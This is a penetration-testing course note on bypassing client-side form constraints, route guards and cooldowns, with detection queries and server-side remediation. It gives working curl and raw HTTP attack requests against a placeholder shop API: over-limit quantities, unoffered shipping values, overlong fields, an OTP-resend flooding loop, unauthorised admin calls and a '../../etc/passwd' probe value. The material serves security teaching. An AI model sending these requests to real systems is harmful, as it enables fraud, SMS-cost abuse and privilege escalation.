# Client Enforced Constraint Bypass

Family E of the logic taxonomy: every rule whose entire enforcement is an HTML attribute, a line of JavaScript, or a screen the mobile app declines to render — and the raw HTTP request that ignores all three.

> [!warning] Authorised use only
> The requests in this note are indistinguishable from ordinary application traffic; the only difference is that they were not produced by the UI. That makes it easy to change more state than you intended — an over-long field that corrupts a record, an unrendered option that provisions something real, a hidden field that grants a role. Test only with written authorisation, prefer staging, change one constraint at a time so you know what caused the effect, and agree in advance how the records you create will be cleaned up.

---

## Overview

Every client-side constraint is a **user-experience feature that has been mistaken for a control**. MDN is unambiguous about it: "Never trust data passed to your server from the client. Even if your form is validating correctly and preventing malformed input on the client-side, a malicious user can still alter the network request", and client-side validation "should not be considered an exhaustive security measure". The constraint still has value — it stops honest mistakes and saves a round trip — but it stops nothing else, because the browser is the attacker's software running on the attacker's machine.

The surface is wider than the form:

| Where the constraint lives | Examples | What it costs to remove |
| --- | --- | --- |
| **HTML attributes** | `required`, `minlength`, `maxlength`, `min`, `max`, `step`, `pattern`, `type` | Nothing — send the request directly |
| **Element state** | `disabled`, `readonly`, `hidden` | Nothing |
| **Rendered choices** | `<select>` options, radio groups, buttons not drawn | Nothing — the value the UI omits is often still accepted |
| **JavaScript validators** | `onsubmit` handlers, React Hook Form, Angular `Validators`, Zod on the client | Nothing |
| **SPA route guards** | `canActivate`, a redirect when `user.role !== 'admin'` | Nothing — the guard protects a *view*, the data comes from an API |
| **Client-side timers and counters** | OTP resend cooldowns, "3 attempts remaining", debounce | Nothing |
| **Client-side calculation** | Totals, tax, shipping computed in the browser and posted back | Nothing, and see [[Trust-Boundary-Confusion]] |
| **Mobile and thick clients** | Any check in an app the user has installed | A proxy and a CA certificate |

> [!info] Family E versus Family A
> [[Trust-Boundary-Confusion]] is about *where the data came from* — a value the server itself produced and then believed on the way back. This note is about *where the rule was enforced*. They meet constantly: a hidden `price` field is both a round-tripped value and a client-enforced constraint. The distinction matters for the fix. Family E is repaired by **re-enforcing the rule on the server**; Family A is repaired by **not accepting the value at all**. Adding a server-side check that the submitted price is a positive decimal is a genuine Family E fix and does nothing whatsoever about Family A. [[Business-Logic-Flaw-Taxonomy]] holds the placement of both.

---

## How It Works

### The HTML attributes, and exactly what each one does not do

MDN names eight attributes for built-in form validation: `required`, `minlength`, `maxlength`, `min`, `max`, `step`, `type` and `pattern`. All eight are implemented by the browser's constraint-validation algorithm, and every one of them is absent from the HTTP request that results.

```html
<form method="POST" action="/api/orders">
  <input type="number" name="quantity" min="1" max="5" step="1" required>
  <input type="text"   name="voucher"  maxlength="10" pattern="[A-Z0-9]{10}">
  <input type="email"  name="notify"   required>
  <input type="hidden" name="price"    value="899.00">
  <input type="text"   name="tier"     value="standard" readonly>
  <input type="text"   name="ref"      value="WEB" disabled>
  <select name="shipping">
    <option value="standard">Standard</option>
    <option value="express">Express (+£9.99)</option>
  </select>
</form>
```

The request that form produces carries `quantity`, `voucher`, `notify`, `price`, `tier` and `shipping` — and **not** `ref`, because a `disabled` control is not submitted. Every constraint above is gone by the time the server sees it.

Two attributes deserve individual treatment because they behave differently and testers routinely conflate them. MDN states the distinction plainly: `disabled` "makes the element not mutable, focusable, or even submitted with the form", whereas the difference between the two is that "read-only controls can still function and are still focusable, whereas disabled controls can not receive focus and are not submitted with the form".

- **`readonly`** — the value *is* submitted, and it is entirely under the user's control. A `readonly` field is a hidden field with a visible value.
- **`disabled`** — the value is *not* submitted at all. This creates a second, less obvious attack: the server takes its "field absent" path, which may fall through to a default that is more permissive than the value the UI displayed. Always probe a disabled field **both ways** — present with a value you chose, and absent.

`maxlength` is worth its own mention because the server-side consequence is different in kind. Where a length limit exists only in the browser, the server's storage becomes the limiter: a value longer than the column truncates silently in a non-strict MySQL configuration (losing data and possibly changing meaning — an email truncated at the `@` is a different address), errors in PostgreSQL, or is accepted whole into a `TEXT` column where it becomes a stored-payload vector. The length probe is therefore three separate tests: just over the stated limit, far over it (10 000 characters), and enormous (1 MB), because the three exercise validation, storage and resource limits respectively.

### Unrendered choices

A `<select>` is an allow-list on the client and nothing on the server unless the server has its own. The productive question is not "what does the dropdown offer?" but **"what does the backend accept?"** — and the answer usually includes values the UI has never rendered: an internal `free` shipping method, a `staff` price tier, a `test` payment method, a `draft` status, a legacy `admin` role from before the roles were renamed.

The values are rarely secret. They are in the JavaScript bundle, in an API's own enum documentation, in the response body of a neighbouring endpoint, in the error message that comes back when you send garbage ("must be one of: standard, express, free, courier"), and in the mobile app's resources. See [[Analyzing-JavaScript-Files]].

The same reasoning applies to **buttons that are not drawn**. An "Approve" or "Delete user" button rendered only when `user.role === 'admin'` hides a route that may check nothing at all — at which point the finding is broken access control rather than a logic flaw, and belongs with [[Unprotected-Admin-Functionality]] and [[Access-Control-Vulnerabilities-in-Web-Applications]].

### Single-page applications: the guard protects the view, not the data

```javascript
// VULNERABLE as a security control: this is a routing decision, not authorisation.
const routes = [
  { path: '/admin', component: AdminPanel, canActivate: [() => user.role === 'admin'] },
];

// The data still comes from an API that must make its own decision:
//   GET /api/admin/users        <- is THIS authorised?
```

Route guards, conditional rendering and feature flags evaluated in the client are all the same thing: a decision about what to draw. The API behind the drawing is the security boundary, and the guard's existence often means nobody wrote a second check. Feature flags are a particularly reliable source, because a flag object fetched by the client (`{"betaPricing":false,"canExportAll":false,"isInternal":false}`) both reveals the feature names and can be flipped locally to make the client exercise endpoints it otherwise never calls.

### Client-side timers, counters and rate limits

A resend-OTP button that greys out for 60 seconds, a "3 attempts remaining" counter rendered from a client-side variable, a debounce on a search box, an upload progress limit — each is a UI affordance implemented in JavaScript. Sending the underlying request directly ignores all of them. The OTP resend case is the one with real consequences: an unlimited resend loop is an SMS-cost denial-of-wallet and, where each resend issues a *new* valid code without invalidating the old, it widens the guessing window rather than narrowing it. Where the counter is a genuine server-side one, the failure mode changes to a race — see [[Limit-Overrun-Races]] — and the two are distinguished by whether *sequential* requests bypass it.

### Client-side calculation

Totals, tax, shipping and eligibility computed in the browser and posted back are simultaneously this family and [[Trust-Boundary-Confusion]]. The tell is a request body containing a value that is derivable from other values in the same body — `subtotal`, `tax`, `total`, `discount_amount`, `shipping_cost`. If the server recomputes them it should not accept them; if it accepts them it probably does not recompute them. Test by sending an internally *inconsistent* body: correct line items, wrong total.

### Mobile and thick clients are just another view

"The mobile app validates it" is the same sentence as "the JavaScript validates it", spoken with more confidence. The app runs on hardware the user owns. Certificate pinning, root and jailbreak detection, and obfuscation raise the cost of interception; they do not change who the boundary is. Two clients, one API, one enforcement point — and it is not in either client.

Practically, intercepting a mobile client means running `mitmproxy` as the device's proxy and installing its CA on the device:

```bash
# mitmproxy 12.2.3 is installed here. Start it, then set the device's proxy to this host:8080
# and install the CA from http://mitm.it on the device.
mitmdump --listen-port 8080 --set block_global=false -w /tmp/mobile.mitm

# Replay what the app sent, without the app.
mitmdump -r /tmp/mobile.mitm --flow-detail 3
```

Pinning defeats that and needs a platform-specific bypass, which is out of scope here; the point for this note is that once you have the request, the app's validation is irrelevant. The wider mobile methodology lives outside this course.

---

## Finding It

### Step 1 — Extract every constraint the client states

Harvest the constraints mechanically rather than by eye. Each one is a claim about a rule, and each claim is a test case.

```bash
# Pull the form controls and their constraint attributes out of a rendered page.
curl -sS -H 'Cookie: session=REDACTED' https://target.example.com/checkout \
  | grep -oE '<(input|select|textarea|option|button)[^>]*>' \
  | grep -E 'name=|value=|min=|max=|maxlength=|minlength=|pattern=|step=|required|disabled|readonly|hidden'
```

```bash
# Enum values and feature-flag names the bundle knows about.
curl -sS https://target.example.com/static/app.js \
  | grep -oE '(shipping|status|role|tier|plan|method|type)\s*:\s*\[[^]]{0,200}\]' | head -40
curl -sS https://target.example.com/static/app.js \
  | grep -oE '"(is|can|has|allow|enable)[A-Z][A-Za-z]{2,30}"' | sort -u | head -40
```

Then build the ledger. The rightmost column is the deliverable:

| Field | Client constraint | Probe | Server enforces? |
| --- | --- | --- | --- |
| `quantity` | `min="1" max="5" step="1"` | `0`, `-1`, `6`, `2.5`, `2147483648` | ? |
| `voucher` | `maxlength="10" pattern="[A-Z0-9]{10}"` | 11 chars, 10 000 chars, `../../etc/passwd` | ? |
| `notify` | `type="email" required` | Omit it; `not-an-email`; a second address | ? |
| `price` | hidden, `899.00` | `1.00`; omit the field | ? |
| `tier` | `readonly`, `standard` | `enterprise` | ? |
| `ref` | `disabled`, `WEB` | Send `WEB`; send `PARTNER`; send nothing | ? |
| `shipping` | two `<option>` values | `free`, `courier`, `` (empty), `Standard` | ? |

### Step 2 — Send the request, not the form

Do not "edit the DOM and click submit". It is slower, it re-runs framework-level validation you may not have noticed, and it does not tell you what the server received. Capture the real request once and reissue it directly.

```bash
# Capture the genuine request.
mitmdump --listen-port 8080 -w /tmp/checkout.mitm '~u /api/orders'

# Reissue it with one constraint removed at a time.
curl -sS -i --http2 -X POST https://target.example.com/api/orders \
  -H 'Content-Type: application/x-www-form-urlencoded' -H 'Cookie: session=REDACTED' \
  --data 'sku=LAPTOP-14&quantity=6&voucher=ABCDEFGHIJK&price=899.00&tier=standard&shipping=standard'
```

> [!important] One constraint at a time
> A request that violates six constraints at once and succeeds tells you nothing about which six the server ignores — and a request that *fails* tells you even less, because one rejected field masks five accepted ones. Change one value per request, record the result, and only combine at the end to demonstrate impact.

### Step 3 — Probe the three special cases

1. **Absent versus present.** For every `disabled` field, and every optional field, send it with a value and then omit it entirely. Server-side defaults for missing fields are a distinct code path and are frequently more permissive than anything the UI can produce.
2. **Values outside the rendered enum.** Send a plausible unlisted value, then an obviously invalid one. The *error message* for the invalid one often enumerates the valid set for you.
3. **Consistency.** Send a body whose derived values contradict its inputs — three line items and a total of `1.00`, a `quantity` of 2 and a `line_total` for 1. Whichever the server believes is the one it is not computing.

### Step 4 — Check the other clients

Fetch the mobile app's API traffic, the public API documentation, and any partner or v1 endpoint. Constraints enforced on the web are frequently absent from an API written for a client that "would never send that". [[Identify-Application-Entry-Points]] covers the surface enumeration; a `405 Method Not Allowed` or a versioned path (`/api/v1/` alongside `/api/v2/`) is a strong lead.

---

## Exploitation

### Ignoring `min`, `max` and `step`

```http
POST /api/orders HTTP/2
Host: target.example.com
Cookie: session=REDACTED
Content-Type: application/x-www-form-urlencoded
Content-Length: 60

sku=LAPTOP-14&quantity=500&price=899.00&shipping=standard
```

```http
HTTP/2 201
Content-Type: application/json

{"order_id":"ORD-4471","lines":[{"sku":"LAPTOP-14","quantity":500}],"total":"449500.00"}
```

The form said `max="5"`. Escalate along two axes — the *value* (`0`, `-1`, `2.5`, `2147483648`, covered in [[Numeric-and-Currency-Abuse]]) and the *consequence* (does 500 reserve 500 units of stock, and is that stock released if the order is abandoned?). The second axis is often the more serious finding: an inventory reservation with no upper bound is a denial-of-service against the shop.

### Submitting a `readonly` value, and both halves of `disabled`

```http
POST /api/profile HTTP/2
Host: target.example.com
Cookie: session=REDACTED
Content-Type: application/json
Content-Length: 74

{"name":"Test User","tier":"enterprise","ref":"PARTNER"}
```

Then the second half of the `disabled` probe — the same request with the field removed:

```http
POST /api/profile HTTP/2
Host: target.example.com
Cookie: session=REDACTED
Content-Type: application/json
Content-Length: 52

{"name":"Test User","tier":"enterprise"}
```

Compare the resulting record. A `ref` that defaults to something other than `WEB` when omitted is a finding the "tamper with the value" test would never have produced.

### Choosing an option the dropdown never offered

```http
POST /api/orders HTTP/2
Host: target.example.com
Cookie: session=REDACTED
Content-Type: application/x-www-form-urlencoded
Content-Length: 54

sku=LAPTOP-14&quantity=1&shipping=free&price=899.00
```

```http
HTTP/2 201
Content-Type: application/json

{"order_id":"ORD-4472","shipping_method":"free","shipping_cost":"0.00","total":"899.00"}
```

Sweep the candidate set rather than guessing one at a time, and let the error responses tell you which exist:

```bash
for m in free courier internal staff test overnight DEFAULT '' null 0; do
  printf '%-12s ' "$m"
  curl -sS -o /dev/null --http2 -X POST \
    -H 'Content-Type: application/x-www-form-urlencoded' -H 'Cookie: session=REDACTED' \
    --data "sku=LAPTOP-14&quantity=1&shipping=$m" \
    -w '%{http_code} %{size_download}\n' https://target.example.com/api/orders
done
```

A distinct response length for one value is the signal; the status is frequently `200` or `201` throughout.

### Overrunning `maxlength`

```http
POST /api/profile HTTP/2
Host: target.example.com
Cookie: session=REDACTED
Content-Type: application/json
Content-Length: 10265

{"display_name":"AAAAAAAA... (10000 chars) ...AAAA"}
```

Read the record back. Four distinct outcomes, four distinct findings: accepted whole (storage is unbounded — check where it is rendered, because it is now a stored-input sink), silently truncated (data corruption, and a truncation boundary worth probing with a value whose meaning changes when cut), rejected with a clean error (correct behaviour), or a `500` with a database error (see [[Debug-and-Error-Leakage]]).

### Defeating a client-side cooldown

```bash
# The UI greys the button for 60 seconds. The endpoint does not care.
for i in $(seq 5); do
  curl -sS -o /dev/null --http2 -X POST \
    -H 'Content-Type: application/json' -H 'Cookie: session=REDACTED' \
    -d '{"channel":"sms"}' \
    -w '%{http_code} %{size_download}\n' https://target.example.com/api/otp/resend
done
```

Five SMS messages in under a second is the finding — a cost to the client and, where each resend issues a fresh valid code without invalidating its predecessor, a widening of the guessing window rather than a narrowing of it. Keep the burst to the minimum that demonstrates it: every request is a real message to a real phone, and the phone should be a test handset you control.

### Reaching a screen the client refuses to draw

```http
GET /api/admin/users?page=1&size=100 HTTP/2
Host: target.example.com
Cookie: session=REDACTED
Accept: application/json
```

If a non-admin session gets `200` with data, the admin panel's route guard was the only control. That is a broken-access-control finding first and a client-enforcement finding second; report it as the former, and see [[Unprotected-Admin-Functionality]] and [[Access-Control-Vulnerabilities-in-Web-Applications]].

---

## Impact

| Aspect | Detail |
| --- | --- |
| Severity in isolation | Frequently Low on its own — a bypassed `maxlength` with a well-behaved server is often [[Informational-Only-Issues]] |
| Severity as an enabler | This is where it earns its place: removing the client constraint is step one of nearly every other finding in the module, and it is what turns "the UI does not allow that" into a working exploit |
| Financial | Direct where the constraint bounded a price, quantity, shipping method or tier |
| Authorisation | Vertical escalation where the constraint was a route guard, a hidden button or an unrendered role value |
| Integrity | Records outside the ranges and enumerations the rest of the system assumes, which then break reporting, exports and downstream integrations |
| Availability and cost | Unbounded quantities reserving stock; uncapped SMS, email or export operations |
| Primary CWEs | [CWE-602](https://cwe.mitre.org/data/definitions/602.html), [CWE-20](https://cwe.mitre.org/data/definitions/20.html), [CWE-472](https://cwe.mitre.org/data/definitions/472.html), [CWE-1284](https://cwe.mitre.org/data/definitions/1284.html) |
| OWASP WSTG | WSTG-BUSL-01 (business-logic data validation), WSTG-BUSL-07 (defenses against application misuse) |

> [!note] Do not report the constraint — report the consequence
> "The `max` attribute can be bypassed" is a sentence about HTML and will be closed as informational. "A quantity of 500 is accepted, reserving 500 units of stock against an order that is never paid for" is a sentence about the business. Always carry the finding through to what the server *did* with the value; if the server rejected it, there is no finding, and saying so is the honest outcome.

---

## Detection

> [!important] The absence of the flaw is what produces the telemetry
> This family has an unusual detection property, and it is worth stating plainly to whoever receives the report: **a correctly-validating server generates the signal; a vulnerable one generates nothing.** If the server re-enforces every client constraint, each bypass attempt becomes a logged rejection and a clean detection. If the server does not, the malicious request is indistinguishable from a legitimate one, because it *is* a legitimate one as far as the code is concerned. There is no telemetry to add that substitutes for the fix — the fix *is* the telemetry.

### The rejection log is the detection

Once server-side validation exists, log every rejection with the field name, the constraint violated, the received value (truncated and sanitised) and the actor. Then:

- **Any rejection at all on a field the UI constrains is a probe.** A browser using the application normally cannot produce a `quantity` of 500 on a form with `max="5"` — the constraint-validation algorithm stops it. So the signal is not a rate, it is a boolean, and the alert threshold is one.
- **A sweep across many fields from one session in a short window** is the ledger in Step 1 being executed against the target.
- **A rejected enum value** tells you someone is enumerating the allow-list, and the value they tried tells you what they think exists.

### Data-integrity assertions, for the period before the fix

Historical abuse is visible in the stored data, which is where to look when the finding is "this has been exploitable for two years":

```sql
-- Values outside the range the UI can produce.
SELECT id, order_id, quantity FROM order_line WHERE quantity NOT BETWEEN 1 AND 5;

-- Enum values no dropdown ever offered.
SELECT DISTINCT shipping_method FROM orders
 WHERE shipping_method NOT IN ('standard','express');

-- Field lengths beyond the client's maxlength: the truncation and overflow tell.
SELECT id, LENGTH(display_name) AS len FROM users WHERE LENGTH(display_name) > 50;

-- Rows whose derived values disagree with their inputs: client-side calculation trusted.
SELECT o.id, o.total, SUM(l.quantity * l.unit_price) AS computed
  FROM orders o JOIN order_line l ON l.order_id = o.id
 GROUP BY o.id, o.total HAVING o.total <> SUM(l.quantity * l.unit_price);

-- Privileged values held by accounts with no administrative grant behind them.
SELECT id, email, tier FROM users
 WHERE tier NOT IN ('standard','plus')
   AND id NOT IN (SELECT subject_user_id FROM admin_action WHERE kind = 'tier_change');
```

### Business metrics

The distributions the product team already tracks make client-bypass visible without any security context: **order quantity distribution** with an alert on anything above the UI maximum; **share of orders by shipping method**, where a method the UI does not offer appearing at all is the whole detection; **share of accounts by tier** against the tiers sales has actually sold; and **OTP, SMS and email volume per user per hour**, where a client-side cooldown was the only limiter.

### What does not work

A WAF sees a well-formed field with a plausible value. Scanners do not know the business range; `quantity=500` is not a signature. And front-end testing — including end-to-end browser tests — cannot find this class *by construction*, because those tests drive the very UI that enforces the constraint. The test that finds it is a server-side contract test asserting the API **rejects** what the UI cannot send, and its absence is the root cause worth writing up.

---

## Remediation

### 1. Every client constraint gets a server-side twin

Make it mechanical rather than a matter of judgement. For each of the eight validation attributes MDN names, there is one server-side equivalent, and the server's version is the only one that counts:

| Client constraint | Server-side twin |
| --- | --- |
| `required` | Reject when the field is absent, empty or null — and define which of the three you mean |
| `minlength` / `maxlength` | Explicit length bounds, checked before storage, matched to the column width |
| `min` / `max` / `step` | Numeric range and granularity checks, matched to the storage width — see [[Numeric-and-Currency-Abuse]] |
| `pattern` | The same regular expression, anchored, applied server-side, with a bounded input length |
| `type="email"` / `type="url"` | Real parsing and normalisation, not a regex, plus verification where the address matters |
| `<select>` / radio options | An allow-list enumeration owned by the server; reject anything not in it |
| `readonly` / `hidden` | The field is not accepted at all — bind with an allow-list ([[Trust-Boundary-Confusion]]) |
| `disabled` | Define the absent-field behaviour explicitly; never default to a more permissive value |

### 2. Validate against a schema that rejects, rather than a handler that checks

A declarative schema at the edge of every endpoint is both stronger and cheaper than scattered `if` statements, and it is what makes the detection above possible.

```python
# SECURE: one schema, applied before any handler logic. Unknown fields are an ERROR.
from pydantic import BaseModel, Field, ConfigDict
from typing import Literal

class OrderRequest(BaseModel):
    model_config = ConfigDict(extra="forbid")        # reject unknown fields, never ignore

    sku:      str   = Field(pattern=r"^[A-Z0-9-]{3,20}$")
    quantity: int   = Field(ge=1, le=5)
    shipping: Literal["standard", "express"]         # the allow-list lives here
    notify:   str   = Field(max_length=254)
    # price, tier and total are absent by design: the server derives them.
```

`extra="forbid"` — and its equivalents, `additionalProperties: false` in JSON Schema, `.strict()` in Zod, `fail-on-unknown-properties` in Jackson — is the line that converts a silent acceptance into a logged rejection.

### 3. Reject, and say so; never clamp silently

Clamping `quantity=500` to `5` hides the attack, destroys the only detection signal this family offers, and produces an order the customer did not place. Return a `400` naming the field, log it, and let the client re-render.

### 4. The client is a view; the API is the boundary

Route guards, conditional rendering and feature flags decide what to *draw*. Every endpoint behind them makes its own authorisation decision, independently, every time — including endpoints the UI only calls from an admin screen. Feature flags that gate access rather than appearance must be evaluated server-side on each request; a flag object sent to the client is a hint, and it also tells the attacker the feature exists.

### 5. One enforcement point for all clients

Web, mobile, partner API and internal tooling share the validation, because they share the endpoint. If a constraint exists in the mobile app and not in the web app, it exists nowhere. Where an API is genuinely shared, the schema belongs in the API layer, not in each client, and the clients' constraints are generated from it so they cannot drift.

### 6. Test that the server rejects

Add a contract test per constraint asserting the API returns `400` for the value the UI cannot send: quantity `0`, `6` and `2147483648`; an eleventh character in the voucher; `shipping=free`; `tier=enterprise`; the profile update with `role` present. These tests are cheap, they are the exact inverse of the tests developers write, and they are the artefact that stops the constraint drifting back out of the server during the next refactor. See [[Source-Code-Review-Methodology]] for slotting the review pass alongside them.

---

## References

- [MDN — Client-side form validation ("Never trust data passed to your server from the client")](https://developer.mozilla.org/en-US/docs/Learn_web_development/Extensions/Forms/Form_validation)
- [MDN — The `disabled` attribute: disabled controls are not submitted with the form](https://developer.mozilla.org/en-US/docs/Web/HTML/Reference/Attributes/disabled)
- [MDN — The `readonly` attribute](https://developer.mozilla.org/en-US/docs/Web/HTML/Reference/Attributes/readonly)
- [WHATWG HTML Standard — Constraint validation](https://html.spec.whatwg.org/multipage/form-control-infrastructure.html#constraints)
- [OWASP WSTG — 4.10.1 Test Business Logic Data Validation (WSTG-BUSL-01)](https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/10-Business_Logic_Testing/01-Test_Business_Logic_Data_Validation)
- [OWASP WSTG — 4.10.7 Test Defenses Against Application Misuse (WSTG-BUSL-07)](https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/10-Business_Logic_Testing/07-Test_Defenses_Against_Application_Misuse)
- [OWASP Cheat Sheet Series — Input Validation](https://cheatsheetseries.owasp.org/cheatsheets/Input_Validation_Cheat_Sheet.html)
- [CWE-602 — Client-Side Enforcement of Server-Side Security](https://cwe.mitre.org/data/definitions/602.html)
- [CWE-20 — Improper Input Validation](https://cwe.mitre.org/data/definitions/20.html)
- [CWE-1284 — Improper Validation of Specified Quantity in Input](https://cwe.mitre.org/data/definitions/1284.html)
- [mitmproxy documentation — transparent proxying and CA installation](https://docs.mitmproxy.org/stable/concepts-certificates/)

---

## Related

- [[Business-Logic-Flaw-Taxonomy]] — the five-family model; this note is Family E, and the taxonomy places it against Family A.
- [[Trust-Boundary-Confusion]] — the sibling family: the value the server round-tripped through the client, rather than the rule it left there.
- [[Numeric-and-Currency-Abuse]] — what the server does with the quantity and price once `min`, `max` and `step` are gone.
- [[Flow-Order-Bypass]] — the multi-step version, where the sequence of screens was the only thing ordering the steps.
- [[Coupon-and-Discount-Stacking]] — the "apply" button disabled below the minimum spend, and the single-code text box that hides an array parameter.
- [[Mass-Action-Abuse]] — the UI permits one at a time; the request permits a thousand.
- [[Limit-Overrun-Races]] — how to tell a client-side counter from a server-side one that loses a race.
- [[Access-Control-Vulnerabilities-in-Web-Applications]] — where an unrendered button turns out to be an unprotected endpoint.
- [[Unprotected-Admin-Functionality]] — the concrete case of a screen hidden by the client and an endpoint guarded by nothing.
- [[Analyzing-JavaScript-Files]] — extracting enum values, feature-flag names and hidden endpoints from the bundle.
- [[Identify-Application-Entry-Points]] — finding the other clients' endpoints, where the constraint may never have existed.
- [[Informational-Only-Issues]] — the bar this finding has to clear when the server turns out to validate correctly after all.
- [[Debug-and-Error-Leakage]] — the errors an over-long or out-of-range value produces on the way through.
